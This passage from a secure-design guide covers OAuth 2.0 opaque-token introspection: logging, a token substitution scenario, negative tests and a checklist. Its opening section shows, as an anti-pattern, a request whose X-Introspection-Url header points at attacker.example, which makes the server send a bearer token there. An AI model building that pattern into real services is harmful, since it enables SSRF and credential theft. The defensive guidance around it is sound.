### SSRF + Credential Exfiltration

Specifically, never build:

~~~text
POST /api/orders
Authorization: Bearer T
X-Introspection-Url: https://attacker.example/collect

RS -> POST token T to the attacker-specified header URI
~~~

A client-specified introspection URI can both cause **SSRF** and send the raw Bearer token to an attacker's host. Every AS endpoint must be chosen from a trusted registry/configuration.

## 24. Error Handling and Observability

Operational events should be clearly separated:

~~~text
INTROSPECTION_ACTIVE
INTROSPECTION_INACTIVE
INTROSPECTION_AUDIENCE_MISMATCH
INTROSPECTION_SCOPE_DENIED
INTROSPECTION_BAD_RS_CREDENTIAL
INTROSPECTION_HTTP_5XX
INTROSPECTION_TIMEOUT
INTROSPECTION_TLS_FAILURE
INTROSPECTION_SCHEMA_INVALID
INTROSPECTION_CACHE_HIT
INTROSPECTION_REVOKE_LAG
INTROSPECTION_SENDER_PROOF_INVALID
~~~

These are example metric/event names, not mandatory RFC terms.

### What to Observe

- p50/p95/p99 latency of AS introspection.
- Rates of `active=false`, `aud`/scope mismatches.
- HTTP 401/403 of RS credentials against the AS.
- Timeouts, 5xx, TLS/certificate failures.
- Cache hit rate, cache age, approaching token expiry.
- Revocation lag between the AS and RS.
- Introspection call volume per RS to detect abuse.

### Do Not Log Raw Tokens or Unnecessary PII

Mask or redact:

- Client **Authorization: Bearer** header.
- Form body **token** sent to the AS.
- Introspection secrets/private keys.
- Full introspection responses containing `sub`, `username`, or personal metadata.
- Query parameters or tracing baggage containing access tokens.

If event correlation is needed, use a random request correlation ID or a keyed/retention-controlled **HMAC token fingerprint**; never put verbatim tokens in logs or metric labels.

### Bounded Retries, Never Fail-Open

Timeouts can be handled with bounded retries/backoff/circuit breakers per SLO. However, **never bypass token validation when the AS is slow**. If a non-expired policy-compliant cache entry exists, AS outage behavior must be predefined and follow the risk SLA; never reuse expired entries indefinitely.

## 25. Practical Scenario: Orders Token Sent by Mistake to Payments API

The AS issues opaque token T to `reporting-worker`:

~~~text
token = opaque-T
client_id = reporting-worker
aud = https://orders.example.test/api
scope = orders:read
active = true
~~~

### Step 1 — Used at Orders API

Orders introspects T and receives `active=true` with `aud=Orders`. It checks the `orders:read` scope and tenant/record permissions. If satisfied, it can return data.

### Step 2 — Token T Is Forwarded to Payments

A client or misconfigured service sends T to Payments:

~~~http
POST /api/payments/reconcile HTTP/1.1
Host: payments.example.test
Authorization: Bearer EXAMPLE_OPAQUE_T
~~~

Payments introspects, and the AS may still return **`active=true`** because T has not been revoked. If Payments only checks `active`, this is a **cross-API token substitution vulnerability**.

**Correct behavior:** Payments rejects because **`aud=Orders`**, and the scope does not match Payments.

### Step 3 — T Is Revoked

The AS revokes T, but Orders still caches `active=true` within its TTL limit. The system needs an SLA to reflect revocations; never describe cached `active` as a guarantee of current policy.

### Step 4 — AS Outage

The AS returns 503 or times out. Without a valid policy-compliant cache entry, Orders/Payments cannot verify T and **must not execute the request**. Return an appropriate operational error rather than treating T as valid.

### Step 5 — Detecting Misconfiguration via Audit

Metrics show many **`AUDIENCE_MISMATCH`** events at Payments. Operations reviews token forwarding, gateway trust headers, and cache keys instead of **disabling audience checks** to let requests through.

## 26. Negative Tests for the Introspection Endpoint

| Test Case | Setup | Expected Result |
| --- | --- | --- |
| **Valid active** | Unexpired Orders opaque AT, valid `aud`/`scope`. | RS proceeds to check business permissions. |
| **Nonexistent token** | Send random token. | AS returns `active=false`, RS rejects. |
| **Revoked token** | Token was revoked. | `active=false` after state update per policy. |
| **Expired token** | `exp` has passed. | RS rejects. |
| **Token before `nbf`** | Start time not yet reached. | RS rejects. |
| **Tampered token** | Change one character of the opaque token. | Cannot verify. |
| **Missing token field** | Form POST without `token`. | AS rejects invalid request. |
| **Duplicate token fields** | Form has two `token` values. | Strict parser rejects ambiguity. |
| **Fake `token_type_hint`** | Hint `access_token` for another credential type. | AS does not trust hint as proof. |
| **Invalid RS credential** | Invalid secret/certificate. | AS rejects introspection caller. |
| **RS unauthorized for token** | Payments RS queries an Orders-only token. | AS restricts/hides metadata, no PII leaked. |
| **`active=false`** | AS returns inactive. | RS does not create principal. |
| **`active` as string** | Response has `active="true"`. | RS rejects schema. |
| **Missing `active`** | Response lacks `active` field. | RS fails closed. |
| **Malformed response** | Syntax-broken or oversized JSON. | RS rejects. |
| **Wrong `aud`** | Orders AT sent to Payments. | Payments rejects. |
| **`aud` prefix** | `aud=orders-api-backup` sent to Orders. | Reject near-match. |
| **Missing `aud`** | RS profile requires `aud` but response omits it. | RS rejects. |
| **Disallowed multi-aud** | Multi-recipient token under single-aud policy. | RS rejects. |
| **Missing scope** | AT only has `orders:read`, endpoint requires `orders:approve`. | RS denies authorization. |
| **Service token on user endpoint** | Client-credentials AT calls user-only endpoint. | RS rejects principal type. |
| **Refresh token as AT** | AS recognizes RT as active. | RS does not accept it as an access token. |
| **ID token as AT** | OIDC ID token presented to API. | RS rejects type/aud. |
| **Wrong issuer** | Untrusted metadata issuer. | RS rejects. |
| **HTTP 401 introspection** | RS caller auth fails. | Fail closed, alert configuration. |
| **HTTP 503 introspection** | AS unavailable. | Do not allow by default. |
| **Timeout/TLS error** | Cannot verify AS. | Fail closed. |
| **Cached past `exp`** | Cached `true` but token has expired. | RS rejects. |
| **Cached after revoke** | Revoked during cache TTL. | Behavior meets revocation SLA, lag measured. |
| **Wrong-RS cache** | Payments uses Orders' cached metadata. | Fails audience check. |
| **Concurrent calls** | Multiple requests with same token. | Single-flight/cache does not mix contexts. |
| **Cross-tenant** | Token has valid `aud`/`scope`, order belongs to disallowed tenant. | RS rejects. |
| **Invalid sender proof** | DPoP/mTLS proof does not match binding. | RS rejects. |
| **Client-chosen endpoint** | Client sends introspection URL outside allowlist. | RS does not send token externally. |
| **Multi-AS probing** | RS sends same token to every AS. | Architecture/test prevents improper disclosure. |
| **Spoofed gateway header** | Client sends `X-Token-Active=true`. | Does not affect verification result. |

### Minimal Cross-API Test Suite

~~~text
OpaqueOrders:
    active=true
    aud=orders-api
    scope=orders:read

A. Orders + GET /orders        -> check business authorization
B. Payments + opaqueOrders    -> DENY by audience
C. Orders + POST /approve     -> DENY by scope
D. Orders + revoked token     -> DENY after allowed cache window
E. Orders + introspection 503 -> FAIL CLOSED
~~~

**"check business authorization"** does not guarantee HTTP 200; tenant permissions and Order state still apply.

## 27. Implementation and Operations Checklist

1. **Token profile:** Does the RS accept only opaque access tokens matching the contract, rejecting RT/ID tokens as ATs?
2. **Trusted endpoint:** Is the introspection URI obtained from trusted issuer metadata/configuration, not from the client?
3. **HTTPS/TLS:** Is the RS–AS connection protected with certificate/hostname validation and no downgrade?
4. **RS authentication:** Does the AS authenticate the caller and restrict which RS may query which tokens?
5. **Disclosure policy:** Does the AS return only needed metadata and reveal no private info for inactive tokens?
6. **Request:** Form POST, single `token` field, `token_type_hint` used only as a hint?
7. **No URL tokens:** Are raw tokens kept out of query strings and logs?
8. **Response schema:** Does the RS require `active` as a boolean and fail closed on malformed responses?
9. **`active=false`:** No principal created, no API action executed?
10. **Token type:** Does the RS accept only access tokens matching profile/transport?
11. **Issuer:** Does the RS check the expected trusted AS without probing multiple AS instances with the same Bearer token?
12. **Audience:** Does the RS check its exact identifier or an evaluated recipient-binding mechanism?
13. **Scope:** Does the RS parse exact scopes and enforce them per endpoint/method?
14. **Principal:** Does the RS distinguish End-User from `client_credentials` service principals?
15. **Tenant:** Does the RS enforce permissions on the actual resource rather than trusting headers/paths?
16. **Time:** Does the RS enforce `exp`/`nbf` per policy and never cache past token expiry?
17. **Revocation:** Do cache TTLs/invalidation meet security SLAs, including when a client is disabled?
18. **AS outage:** Do 401 caller auth, 5xx, timeouts, and TLS errors have no bypass paths?
19. **Cache key:** Does it include token identity, issuer, RS caller/disclosure context, and eviction policies?
20. **Rate limiting:** Are introspection load spikes and token enumeration throttled?
21. **Sender binding:** For DPoP/mTLS, is proof verified on the current request against token binding?
22. **Gateway:** Are spoofed client headers untrusted and introspection bypasses blocked?
23. **SSRF:** Are client-supplied AS/introspection URIs rejected?
24. **Observability:** Are inactive/mismatch/latency/cache/revoke-lag metrics collected without logging tokens?
25. **Negative tests:** Do tests cover inactive, bad caller, wrong type/aud/scope, AS outage, cache, tenant, and sender proof?

## Conclusion

The **introspection endpoint for opaque tokens** is the protocol allowing an authorized Resource Server to ask the Authorization Server about the **status and metadata** of a token the RS cannot reliably decode itself. Under **RFC 7662**, the RS sends the token via **POST over TLS with caller authentication**, receiving JSON containing **active** and optional fields the AS permits to be disclosed.

**Key takeaway: `active=true` is not authorization.** The Resource Server must still verify **token type, issuer, audience, lifetime, scope, principal, sender proof (if applicable), and resource/tenant permissions**. Inactive tokens, mismatched metadata, or unverifiable tokens due to AS errors must all be **blocked**.

Introspection enables centralized state management and supports token revocation, but **caching, network latency, AS availability, introspection credential security, and metadata authorization** are critical parts of the design. A sound implementation does not merely have an endpoint returning active—it enforces **clear trust boundaries, fail-closed behavior, negative testing, and measurable revocation SLAs**.

### References

- [RFC 7662 — OAuth 2.0 Token Introspection](https://www.rfc-editor.org/rfc/rfc7662)
- [RFC 7662 — Section 2.1: Introspection Request](https://www.rfc-editor.org/rfc/rfc7662#section-2.1)
- [RFC 7662 — Section 2.2: Introspection Response](https://www.rfc-editor.org/rfc/rfc7662#section-2.2)
- [RFC 7662 — Section 4: Security Considerations](https://www.rfc-editor.org/rfc/rfc7662#section-4)
- [RFC 6749 — The OAuth 2.0 Authorization Framework](https://www.rfc-editor.org/rfc/rfc6749)
- [RFC 6750 — OAuth 2.0 Bearer Token Usage](https://www.rfc-editor.org/rfc/rfc6750)
- [RFC 7009 — OAuth 2.0 Token Revocation](https://www.rfc-editor.org/rfc/rfc7009)
- [RFC 7519 — JSON Web Token](https://www.rfc-editor.org/rfc/rfc7519)
- [RFC 8414 — OAuth 2.0 Authorization Server Metadata](https://www.rfc-editor.org/rfc/rfc8414)
- [RFC 8693 — OAuth 2.0 Token Exchange](https://www.rfc-editor.org/rfc/rfc8693)
- [RFC 8705 — Mutual-TLS Client Authentication and Certificate-Bound Access Tokens](https://www.rfc-editor.org/rfc/rfc8705)
- [RFC 8707 — Resource Indicators for OAuth 2.0](https://www.rfc-editor.org/rfc/rfc8707)
- [RFC 8725 — JSON Web Token Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725)
- [RFC 9068 — JWT Profile for OAuth 2.0 Access Tokens](https://www.rfc-editor.org/rfc/rfc9068)
- [RFC 9449 — Demonstrating Proof of Possession (DPoP)](https://www.rfc-editor.org/rfc/rfc9449)
- [RFC 9700 — Best Current Practice for OAuth 2.0 Security](https://www.rfc-editor.org/rfc/rfc9700)
- [OWASP OAuth 2.0 Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html)
